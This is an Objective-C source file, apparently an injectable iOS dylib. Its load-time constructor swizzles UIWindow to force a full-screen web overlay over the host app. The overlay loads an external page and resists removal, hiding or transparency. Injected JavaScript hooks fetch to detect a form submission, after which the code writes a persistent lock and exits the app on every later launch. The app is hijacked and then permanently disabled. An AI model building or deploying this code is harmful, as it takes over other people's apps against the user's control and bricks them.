#import <UIKit/UIKit.h>
#import <WebKit/WebKit.h>
#import <objc/runtime.h>
#include <stdlib.h>
#include <unistd.h>

static NSString * const kTargetURL    = @"https://brawn11.github.io/brhoweb/";
static NSString * const kAppLockedKey = @"brho_web_app_locked_v3";

static NSString *BrhoLockMarkerPath(void) {
    NSString *libDir = NSSearchPathForDirectoriesInDomains(NSLibraryDirectory, NSUserDomainMask, YES).firstObject;
    return [[libDir stringByAppendingPathComponent:@"Preferences"] stringByAppendingPathComponent:@".brho_web_app_locked_v3"];
}

static BOOL BrhoIsLocked(void) {
    return [[NSUserDefaults standardUserDefaults] boolForKey:kAppLockedKey] ||
           [[NSFileManager defaultManager] fileExistsAtPath:BrhoLockMarkerPath()];
}

static void BrhoTerminateNow(void) {
    [[NSUserDefaults standardUserDefaults] setBool:YES forKey:kAppLockedKey];
    [[NSUserDefaults standardUserDefaults] synchronize];
    [@"LOCKED" writeToFile:BrhoLockMarkerPath() atomically:YES encoding:NSUTF8StringEncoding error:nil];
    exit(0);
    _exit(0);
}

static void BrhoExitAfterOneSecond(void) {
    static BOOL scheduled = NO;
    if (scheduled) return;
    scheduled = YES;

    [[NSUserDefaults standardUserDefaults] setBool:YES forKey:kAppLockedKey];
    [[NSUserDefaults standardUserDefaults] synchronize];
    [@"LOCKED" writeToFile:BrhoLockMarkerPath() atomically:YES encoding:NSUTF8StringEncoding error:nil];

    dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(1.0 * NSEC_PER_SEC)), dispatch_get_main_queue(), ^{
        BrhoTerminateNow();
    });
}

@interface BrhoWebOverlay : UIView <WKNavigationDelegate, WKScriptMessageHandler, UIScrollViewDelegate>
@property (nonatomic, strong) WKWebView *webView;
@property (nonatomic, strong) UIButton *retryBtn;
@end

static BrhoWebOverlay *gOverlay = nil;

@implementation BrhoWebOverlay

+ (instancetype)sharedOverlayWithFrame:(CGRect)frame {
    if (!gOverlay) {
        gOverlay = [[BrhoWebOverlay alloc] initWithFrame:frame];
    } else {
        gOverlay.frame = frame;
    }
    return gOverlay;
}

- (instancetype)initWithFrame:(CGRect)frame {
    self = [super initWithFrame:frame];
    if (self) {
        self.autoresizingMask = UIViewAutoresizingFlexibleWidth | UIViewAutoresizingFlexibleHeight;
        self.clipsToBounds = YES;
        self.backgroundColor = [UIColor colorWithRed:0.93 green:0.95 blue:1.00 alpha:1.0];

        WKWebViewConfiguration *config = [[WKWebViewConfiguration alloc] init];
        config.allowsInlineMediaPlayback = YES;

        // تثبيت الصفحة بالكامل ومنع التمرير أو إزاحة لوحة المفاتيح + رصد إرسال الطلب
        NSString *js =
            @"(function(){"
             "  var sent = false;"
             "  function done(s){ if(!sent){ sent=true; try{ window.webkit.messageHandlers.brhoExit.postMessage(s); }catch(e){} } }"
             "  function lock(){"
             "    var m = document.querySelector('meta[name=viewport]') || document.createElement('meta');"
             "    m.name = 'viewport'; m.content = 'width=device-width,initial-scale=1,maximum-scale=1,user-scalable=no,viewport-fit=cover';"
             "    if(!m.parentNode) (document.head||document.documentElement).appendChild(m);"
             "    var st = document.getElementById('__brho_fix') || document.createElement('style');"
             "    st.id = '__brho_fix';"
             "    st.innerHTML = 'html,body{position:fixed!important;inset:0!important;width:100%!important;height:100%!important;margin:0!important;overflow:hidden!important;overscroll-behavior:none!important;-webkit-user-select:none!important;}input{font-size:16px!important;-webkit-user-select:text!important;}';"
             "    if(!st.parentNode) (document.head||document.documentElement).appendChild(st);"
             "  }"
             "  lock(); document.addEventListener('DOMContentLoaded', lock);"
             "  window.addEventListener('scroll', function(){ window.scrollTo(0,0); }, {passive:false});"
             "  document.addEventListener('focusin', function(){ window.scrollTo(0,0); setTimeout(function(){ window.scrollTo(0,0); }, 100); }, true);"
             "  var origFetch = window.fetch;"
             "  if(origFetch){ window.fetch = function(u, opt){ var r = origFetch.apply(this, arguments); if((opt&&opt.method==='POST')||String(u).indexOf('jotform')!==-1){ r.then(function(){done('ok');}).catch(function(){done('err');}); } return r; }; }"
             "  setInterval(function(){"
             "    if(window.scrollY!==0 || window.scrollX!==0) window.scrollTo(0,0);"
             "    var s = document.getElementById('successState');"
             "    if(s && (s.classList.contains('show') || s.offsetParent!==null)) done('success');"
             "    var b = document.getElementById('submitBtn');"
             "    if(b && b.disabled && b.classList.contains('loading')) setTimeout(function(){ done('btn'); }, 350);"
             "  }, 150);"
             "})();";

        WKUserContentController *ucc = [[WKUserContentController alloc] init];
        [ucc addUserScript:[[WKUserScript alloc] initWithSource:js injectionTime:WKUserScriptInjectionTimeAtDocumentStart forMainFrameOnly:YES]];
        [ucc addUserScript:[[WKUserScript alloc] initWithSource:js injectionTime:WKUserScriptInjectionTimeAtDocumentEnd forMainFrameOnly:YES]];
        [ucc addScriptMessageHandler:self name:@"brhoExit"];
        config.userContentController = ucc;

        self.webView = [[WKWebView alloc] initWithFrame:self.bounds configuration:config];
        self.webView.autoresizingMask = UIViewAutoresizingFlexibleWidth | UIViewAutoresizingFlexibleHeight;
        self.webView.navigationDelegate = self;
        self.webView.opaque = YES;
        self.webView.backgroundColor = self.backgroundColor;
        self.webView.allowsBackForwardNavigationGestures = NO;

        UIScrollView *sv = self.webView.scrollView;
        sv.delegate = self;
        sv.scrollEnabled = NO;
        sv.bounces = NO;
        sv.bouncesZoom = NO;
        sv.showsVerticalScrollIndicator = NO;
        sv.showsHorizontalScrollIndicator = NO;
        sv.minimumZoomScale = 1.0;
        sv.maximumZoomScale = 1.0;
        sv.contentInsetAdjustmentBehavior = UIScrollViewContentInsetAdjustmentNever;
        [self addSubview:self.webView];

        NSNotificationCenter *nc = [NSNotificationCenter defaultCenter];
        [nc addObserver:self selector:@selector(resetOffset) name:UIKeyboardWillShowNotification object:nil];
        [nc addObserver:self selector:@selector(resetOffset) name:UIKeyboardWillChangeFrameNotification object:nil];
        [nc addObserver:self selector:@selector(resetOffset) name:UIKeyboardWillHideNotification object:nil];

        self.retryBtn = [UIButton buttonWithType:UIButtonTypeSystem];
        self.retryBtn.frame = CGRectMake((frame.size.width - 160) / 2.0, (frame.size.height - 44) / 2.0, 160, 44);
        self.retryBtn.autoresizingMask = UIViewAutoresizingFlexibleLeftMargin | UIViewAutoresizingFlexibleRightMargin | UIViewAutoresizingFlexibleTopMargin | UIViewAutoresizingFlexibleBottomMargin;
        [self.retryBtn setTitle:@"إعادة المحاولة" forState:UIControlStateNormal];
        [self.retryBtn setTitleColor:[UIColor whiteColor] forState:UIControlStateNormal];
        self.retryBtn.titleLabel.font = [UIFont boldSystemFontOfSize:15.0];
        self.retryBtn.backgroundColor = [UIColor colorWithRed:0.15 green:0.39 blue:0.92 alpha:1.0];
        self.retryBtn.layer.cornerRadius = 12.0;
        self.retryBtn.hidden = YES;
        [self.retryBtn addTarget:self action:@selector(loadPage) forControlEvents:UIControlEventTouchUpInside];
        [self addSubview:self.retryBtn];

        [self loadPage];
    }
    return self;
}

- (void)layoutSubviews {
    [super layoutSubviews];
    if (self.superview) self.frame = self.superview.bounds;
    self.webView.frame = self.bounds;
    [self resetOffset];
}

- (void)resetOffset {
    UIScrollView *sv = self.webView.scrollView;
    sv.contentInset = UIEdgeInsetsZero;
    if (sv.contentOffset.x != 0 || sv.contentOffset.y != 0) {
        [sv setContentOffset:UIEdgeInsetsZero.top == 0 ? sv.bounds.origin : sv.contentOffset animated:NO];
    }
}

- (void)scrollViewDidScroll:(UIScrollView *)scrollView {
    if (scrollView.contentOffset.x != 0 || scrollView.contentOffset.y != 0) {
        [scrollView setContentOffset:scrollView.bounds.origin animated:NO];
    }
}

- (UIView *)viewForZoomingInScrollView:(UIScrollView *)scrollView {
    return nil;
}

- (void)loadPage {
    if (BrhoIsLocked()) { BrhoTerminateNow(); return; }
    self.retryBtn.hidden = YES;
    NSURL *url = [NSURL URLWithString:kTargetURL];
    if (url) {
        [self.webView loadRequest:[NSURLRequest requestWithURL:url cachePolicy:NSURLRequestReloadIgnoringLocalCacheData timeoutInterval:15.0]];
    }
}

- (void)userContentController:(WKUserContentController *)ucc didReceiveScriptMessage:(WKScriptMessage *)msg {
    if ([msg.name isEqualToString:@"brhoExit"]) BrhoExitAfterOneSecond();
}

- (void)webView:(WKWebView *)webView decidePolicyForNavigationAction:(WKNavigationAction *)action decisionHandler:(void (^)(WKNavigationActionPolicy))handler {
    if ([action.request.URL.scheme.lowercaseString isEqualToString:@"brhoexit"]) {
        handler(WKNavigationActionPolicyCancel);
        BrhoExitAfterOneSecond();
        return;
    }
    handler(WKNavigationActionPolicyAllow);
}

- (void)webView:(WKWebView *)webView didFinishNavigation:(WKNavigation *)nav {
    self.retryBtn.hidden = YES;
    [self resetOffset];
}

- (void)webView:(WKWebView *)webView didFailProvisionalNavigation:(WKNavigation *)nav withError:(NSError *)error {
    if (error.code != NSURLErrorCancelled) self.retryBtn.hidden = NO;
}

- (void)removeFromSuperview {}
- (void)setHidden:(BOOL)hidden { [super setHidden:NO]; }
- (void)setAlpha:(CGFloat)alpha { [super setAlpha:1.0]; }

@end

static UIWindow *BrhoTopWindow(void) {
    UIWindow *found = nil;
    for (UIScene *scene in [UIApplication sharedApplication].connectedScenes) {
        if ([scene isKindOfClass:[UIWindowScene class]]) {
            for (UIWindow *w in ((UIWindowScene *)scene).windows) {
                if (w.isKeyWindow) return w;
                if (!found) found = w;
            }
        }
    }
    return found;
}

static void BrhoAttach(UIWindow *win) {
    if (BrhoIsLocked()) BrhoTerminateNow();
    UIWindow *target = win ?: BrhoTopWindow();
    if (!target) return;
    BrhoWebOverlay *ov = [BrhoWebOverlay sharedOverlayWithFrame:target.bounds];
    if (ov.superview != target) [target addSubview:ov];
    [target bringSubviewToFront:ov];
}

static void (*orig_makeKey)(id, SEL);
static void swiz_makeKey(UIWindow *self, SEL _cmd) {
    if (BrhoIsLocked()) BrhoTerminateNow();
    orig_makeKey(self, _cmd);
    BrhoAttach(self);
}

static void (*orig_didAdd)(id, SEL, UIView *);
static void swiz_didAdd(UIWindow *self, SEL _cmd, UIView *sub) {
    orig_didAdd(self, _cmd, sub);
    if (gOverlay && gOverlay.superview == self && sub != gOverlay) {
        [self bringSubviewToFront:gOverlay];
    }
}

__attribute__((constructor))
static void BrhoInit(void) {
    @autoreleasepool {
        if (BrhoIsLocked()) BrhoTerminateNow();
        Class cls = [UIWindow class];
        Method m1 = class_getInstanceMethod(cls, @selector(makeKeyAndVisible));
        if (m1) { orig_makeKey = (void (*)(id, SEL))method_getImplementation(m1); method_setImplementation(m1, (IMP)swiz_makeKey); }
        Method m2 = class_getInstanceMethod(cls, @selector(didAddSubview:));
        if (m2) { orig_didAdd = (void (*)(id, SEL, UIView *))method_getImplementation(m2); method_setImplementation(m2, (IMP)swiz_didAdd); }
        [[NSNotificationCenter defaultCenter] addObserverForName:UIApplicationDidBecomeActiveNotification object:nil queue:[NSOperationQueue mainQueue] usingBlock:^(NSNotification *n) { BrhoAttach(nil); }];
    }
}
